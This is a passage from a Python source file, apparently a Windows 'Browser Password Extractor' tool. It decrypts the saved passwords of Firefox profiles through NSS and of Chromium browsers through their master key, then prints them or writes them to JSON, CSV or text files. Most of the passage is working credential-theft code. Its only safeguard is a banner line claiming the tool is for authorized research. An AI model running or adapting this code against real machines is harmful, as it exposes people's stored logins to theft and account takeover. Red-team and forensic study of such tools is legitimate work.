    logins_path = os.path.join(profile, "logins.json")
    if not os.path.isfile(logins_path):
        return []

    try:
        with open(logins_path, encoding="utf-8") as f:
            data = json.load(f)
    except Exception as exc:
        print(C.err(f"Cannot read logins.json ({profile}): {exc}"))
        return []

    results = []
    for entry in data.get("logins", []):
        url      = entry.get("hostname") or entry.get("formSubmitURL") or ""
        enc_user = entry.get("encryptedUsername", "")
        enc_pass = entry.get("encryptedPassword", "")

        username = nss_decrypt(nss3, enc_user) if enc_user else ""
        password = nss_decrypt(nss3, enc_pass) if enc_pass else ""

        if username is None and password is None:
            continue

        results.append({
            "Profile" : pname,
            "URL"     : url,
            "Username": username or "",
            "Password": password or "",
        })

    return results


# =============================================================================
# Python bitness helpers (32-bit option / auto-relaunch)
# =============================================================================
def get_python_bitness() -> int:
    return 64 if ctypes.sizeof(ctypes.c_void_p) == 8 else 32


def _pe_bits(path: str) -> int | None:
    """Return 32 or 64 from a PE executable header, or None if unreadable."""
    try:
        with open(path, "rb") as f:
            data = f.read(4096)
        if len(data) < 0x40:
            return None
        lfanew = int.from_bytes(data[0x3C:0x40], "little")
        if lfanew <= 0 or lfanew + 6 > len(data):
            return None
        machine = int.from_bytes(data[lfanew + 4:lfanew + 6], "little")
        if machine == 0x8664:
            return 64
        if machine == 0x14C:
            return 32
    except Exception:
        pass
    return None


def find_python_for_bits(bits: int) -> str | None:
    """Find a python.exe of the requested bitness on Windows."""
    candidates: list[str] = []
    win = os.environ.get("WINDIR", r"C:\Windows")

    # Direct well-known paths
    if bits == 32:
        candidates.append(os.path.join(win, "SysWOW64", "python.exe"))
        bases = [os.environ.get("ProgramFiles(x86)"), os.environ.get("ProgramFiles")]
    else:
        candidates.append(os.path.join(win, "Sysnative", "python.exe"))
        candidates.append(os.path.join(win, "System32", "python.exe"))
        bases = [os.environ.get("ProgramFiles"), os.environ.get("ProgramFiles(x86)")]

    for base in bases:
        if not base:
            continue
        try:
            for name in os.listdir(base):
                if name.lower().startswith("python"):
                    exe = os.path.join(base, name, "python.exe")
                    if os.path.isfile(exe):
                        candidates.append(exe)
        except OSError:
            pass

    local = os.environ.get("LOCALAPPDATA")
    if local:
        pyroot = os.path.join(local, "Programs", "Python")
        if os.path.isdir(pyroot):
            try:
                for name in os.listdir(pyroot):
                    exe = os.path.join(pyroot, name, "python.exe")
                    if os.path.isfile(exe):
                        candidates.append(exe)
            except OSError:
                pass

    # Registry (covers installs not in standard folders)
    try:
        import winreg
        view = winreg.KEY_WOW64_32KEY if bits == 32 else winreg.KEY_WOW64_64KEY
        for root in (winreg.HKEY_LOCAL_MACHINE, winreg.HKEY_CURRENT_USER):
            try:
                with winreg.OpenKey(root, r"SOFTWARE\Python\PythonCore", 0,
                                    winreg.KEY_READ | view) as k:
                    i = 0
                    while True:
                        try:
                            ver = winreg.EnumKey(k, i)
                        except OSError:
                            break
                        i += 1
                        try:
                            with winreg.OpenKey(k, ver + r"\InstallPath") as ik:
                                path, _ = winreg.QueryValueEx(ik, "")
                                exe = os.path.join(path, "python.exe")
                                if os.path.isfile(exe):
                                    candidates.append(exe)
                        except OSError:
                            pass
            except OSError:
                pass
    except ImportError:
        pass

    seen: set[str] = set()
    for exe in candidates:
        key = exe.lower()
        if key in seen:
            continue
        seen.add(key)
        if os.path.isfile(exe) and _pe_bits(exe) == bits:
            return exe
    return None


def relaunch_with_python_bits(bits: int) -> None:
    """Re-exec this script with a Python of the requested bitness.

    On success the current process exits with the child's exit code.
    """
    cur = get_python_bitness()
    if cur == bits:
        return
    guard = f"CXW_PY_RELAUNCHED_{bits}"
    if os.environ.get(guard) == "1":
        print(C.warn(f"Already relaunched for {bits}-bit Python; continuing as {cur}-bit."))
        return

    exe = find_python_for_bits(bits)
    if not exe:
        print(C.warn(
            f"No {bits}-bit Python found; continuing with {cur}-bit Python.\n"
            f"  Install a {bits}-bit Python or run the PowerShell script with -Use32Bit."
        ))
        return

    env = dict(os.environ)
    env[guard] = "1"
    child_args = [a for a in sys.argv[1:] if a.lower() != "-use32bit"]
    cmd = [exe, os.path.abspath(__file__), *child_args]
    print(C.info(f"Relaunching with {bits}-bit Python: {exe}"))
    try:
        rc = subprocess.call(cmd, env=env)
    except Exception as exc:
        print(C.warn(f"Relaunch with {bits}-bit Python failed: {exc}"))
        return
    sys.exit(rc)


# =============================================================================
# Firefox main runner
# =============================================================================
def run_firefox(output: str | None) -> None:
    firefox_path, ff_bits = get_firefox_install_path()
    if not firefox_path:
        print(C.err(
            "nss3.dll not found. Firefox must be installed.\n"
            f"  Checked: {', '.join(FIREFOX_INSTALL_CANDIDATES)}"
        ))
        return

    # Architecture check
    ps_bits = get_python_bitness()
    if ps_bits != ff_bits:
        print(C.warn(
            f"Architecture mismatch: Python is {ps_bits}-bit, Firefox is {ff_bits}-bit."
        ))
        if ff_bits in (32, 64):
            print(C.warn(f"Relaunching with matching {ff_bits}-bit Python..."))
            relaunch_with_python_bits(ff_bits)
        print(C.warn(
            f"NSS decryption may fail. Use matching bitness Python (e.g. "
            f"{'C:\\Windows\\SysWOW64' if ff_bits == 32 else 'C:\\Windows\\System32'}"
            f"\\python.exe for {ff_bits}-bit)."
        ))

    profiles = get_firefox_profiles()
    if not profiles:
        print(C.err(f"No Firefox profiles found in:\n  {FIREFOX_PROFILES_DIR}"))
        return

    print(C.info(f"Profiles : {len(profiles)} found"))

    try:
        nss3 = load_nss(firefox_path)
        _log(f"nss3.dll loaded from {firefox_path}")
    except Exception as exc:
        print(C.err(f"Failed to load nss3.dll: {exc}"))
        return

    all_passwords: list[dict] = []

    for prof in profiles:
        pname = os.path.basename(prof)
        profile_path_b = prof.encode("utf-8")

        ret = nss3.NSS_Init(profile_path_b)
        if ret != 0:
            print(C.warn(f"NSS_Init failed for {pname} (code {ret}) - skipping"))
            continue

        _log(f"NSS_Init OK for {pname}")

        found = extract_firefox_passwords(prof, nss3, pname)
        _log(f"  {pname}: {len(found)} password(s)")
        all_passwords.extend(found)

        nss3.NSS_Shutdown()
        _log(f"NSS_Shutdown for {pname}")

    print_summary("Mozilla Firefox", len(profiles), len(all_passwords))

    if all_passwords:
        print_table(all_passwords)
        if output:
            save_output(all_passwords, output)
    else:
        print(C.warn("No saved passwords found."))


# -----------------------------------------------------------------------------
# SHARED OUTPUT
# -----------------------------------------------------------------------------

def print_table(rows: list[dict]) -> None:
    if not rows: return
    cols   = ["Profile", "URL", "Username", "Password"]
    widths = {c: len(c) for c in cols}
    for r in rows:
        for c in cols:
            widths[c] = max(widths[c], len(str(r.get(c, ""))))
    sep = "  "
    hdr = sep.join(f"{c:<{widths[c]}}" for c in cols)
    bar = sep.join("-" * widths[c]      for c in cols)
    print(f"\n{C.head('  -- PASSWORDS --')}\n")
    print(f"{C.BLD}{hdr}{C.RST}")
    print(f"{C.DIM}{bar}{C.RST}")
    for r in rows:
        print(sep.join(f"{str(r.get(c,'')):<{widths[c]}}" for c in cols))
    print()

def save_output(rows: list[dict], path: str) -> None:
    ext = os.path.splitext(path)[1].lower()
    if ext == ".json":
        with open(path, "w", encoding="utf-8") as f:
            json.dump(rows, f, indent=2, ensure_ascii=False)
    elif ext == ".csv":
        import csv
        with open(path, "w", newline="", encoding="utf-8") as f:
            w = csv.DictWriter(f, fieldnames=["Profile", "URL", "Username", "Password"])
            w.writeheader(); w.writerows(rows)
    else:
        with open(path, "w", encoding="utf-8") as f:
            for r in rows:
                f.write(
                    f"Profile  : {r['Profile']}\n"
                    f"URL      : {r['URL']}\n"
                    f"Username : {r['Username']}\n"
                    f"Password : {r['Password']}\n"
                    f"{'-'*50}\n"
                )
    print(C.ok(f"Saved {len(rows)} password(s) -> {path}"))

def print_summary(browser_display: str, profiles: int, total: int) -> None:
    print(f"\n{C.head('  -- SUMMARY --')}\n")
    print(f"  {'Browser'  :<10}: {browser_display}")
    print(f"  {'User'     :<10}: {os.environ.get('USERNAME', '?')}")
    print(f"  {'Profiles' :<10}: {profiles}")
    print(f"  {'Passwords':<10}: {C.ok(str(total)) if total else C.warn('0')}\n")


# -----------------------------------------------------------------------------
# BANNER + MAIN
# -----------------------------------------------------------------------------

BANNER = rf"""
{C.CYN}   _____ _                              _  __  ___           __
  / ___/| |_  _ __ ___   _ __ ___  ___| |/ /_/ _ \ __  __ / /_
 | |    | ' \| '__/ _ \ | '_ ` _ \/ _ \ | '__/ /_\ \\ \/ // __|
 | |___ | | || | | (_) || | | | | |  __/ | |  |  _  | >  < \__ \
  \____||_|_||_|  \___/ |_| |_| |_|\___|_|_|  |_| |_|/_/\_\ ___/{C.RST}

  {C.DIM}Browser Password Extractor  |  github.com/mohanmg04/browser-data-extractor{C.RST}
  {C.YEL}For authorized security research and laboratory environments only.{C.RST}
"""


def chrome_xtract(
    browser:     str,
    verbose:     bool       = False,
    hide_banner: bool       = False,
    output:      str | None = None,
    use32bit:    bool       = False,
) -> None:

    if use32bit:
        relaunch_with_python_bits(32)

    global _V
    _V = verbose

    if not hide_banner:
        print(BANNER)

    display = BROWSER_DISPLAY.get(browser.lower(), browser)
    print(C.info(f"Target : {C.BLD}{display}{C.RST}"))
    _log(f"User   : {os.environ.get('USERNAME','?')}")
    _log(f"SID    : {get_current_sid()}")
    _log(f"Admin  : {is_admin()}")
    _log(f"SYSTEM : {is_system()}")

    # -- Firefox path ----------------------------------------------------------
    if browser.lower() == "firefox":
        run_firefox(output)
        return

    # -- Chromium path ---------------------------------------------------------
    paths = CHROMIUM_PATHS.get(browser.lower())
    if not paths:
        print(C.err(f"Unsupported browser: {browser}")); return

    local_state = paths["local_state"]
    user_data   = paths["user_data"]

    if not os.path.exists(local_state):
        print(C.err(f"Local State not found:\n  {local_state}")); return
    if not os.path.isdir(user_data):
        print(C.err(f"User Data not found:\n  {user_data}")); return

    profiles = get_chromium_profile_dirs(user_data)
    if not profiles:
        print(C.err("No browser profiles found.")); return

    print(C.info(f"Profiles: {len(profiles)} found"))

    blob_type = detect_blob_type(user_data, browser)
    print(C.info(f"Blob type: {blob_type}"))

    try:
        master_key = get_master_key_v20(local_state, browser) if blob_type == "v20" \
                     else get_master_key_v10(local_state)
        print(C.ok("Master key decrypted"))
    except PermissionError as exc:
        print(C.err(str(exc))); return
    except Exception as exc:
        print(C.err(f"Master key error: {exc}")); return

    all_passwords: list[dict] = []
    for prof in profiles:
        pname = os.path.basename(prof)
        found = extract_chromium_passwords(prof, browser, pname, master_key)
        _log(f"  {pname}: {len(found)} password(s)")
        all_passwords.extend(found)

    print_summary(display, len(profiles), len(all_passwords))

    if all_passwords:
        print_table(all_passwords)
        if output:
            save_output(all_passwords, output)
    else:
        print(C.warn("No saved passwords found."))


# =============================================================================
# CLI
# =============================================================================
if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="chrome_xtract_win.py - Browser Password Extractor",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
examples:

  [1] Extract passwords from Chrome
      python chrome_xtract_win.py -Browser chrome

  [2] Extract passwords from Firefox
      python chrome_xtract_win.py -Browser firefox

  [3] Save Chrome passwords as JSON
      python chrome_xtract_win.py -Browser chrome -Output passwords.json

  [4] Save Firefox passwords as CSV
      python chrome_xtract_win.py -Browser firefox -Output passwords.csv

  [5] Verbose run, suppress banner
      python chrome_xtract_win.py -Browser chrome -Verbose -HideBanner
        """,
    )
    parser.add_argument(
        "-Browser",
        required=True,
        choices=ALL_BROWSERS,
        metavar="BROWSER",
        help="chrome | firefox",
    )
    parser.add_argument("-Verbose",    action="store_true", help="Enable verbose / debug output")
    parser.add_argument("-HideBanner", action="store_true", help="Suppress the ASCII banner")
    parser.add_argument("-NoElevate",  action="store_true", help="Skip UAC elevation (WinRM/SSH)")
    parser.add_argument(
        "-Use32Bit", action="store_true",
        help="Relaunch with 32-bit Python if available (useful for 32-bit Firefox/NSS)",
    )
    parser.add_argument(
        "-Output",
        metavar="FILE",
        help="Save passwords to file  (.json / .csv / .txt)",
    )

    args = parser.parse_args()
    chrome_xtract(
        browser     = args.Browser,
        verbose     = args.Verbose,
        hide_banner = args.HideBanner,
        output      = args.Output,
        use32bit    = args.Use32Bit,
    )
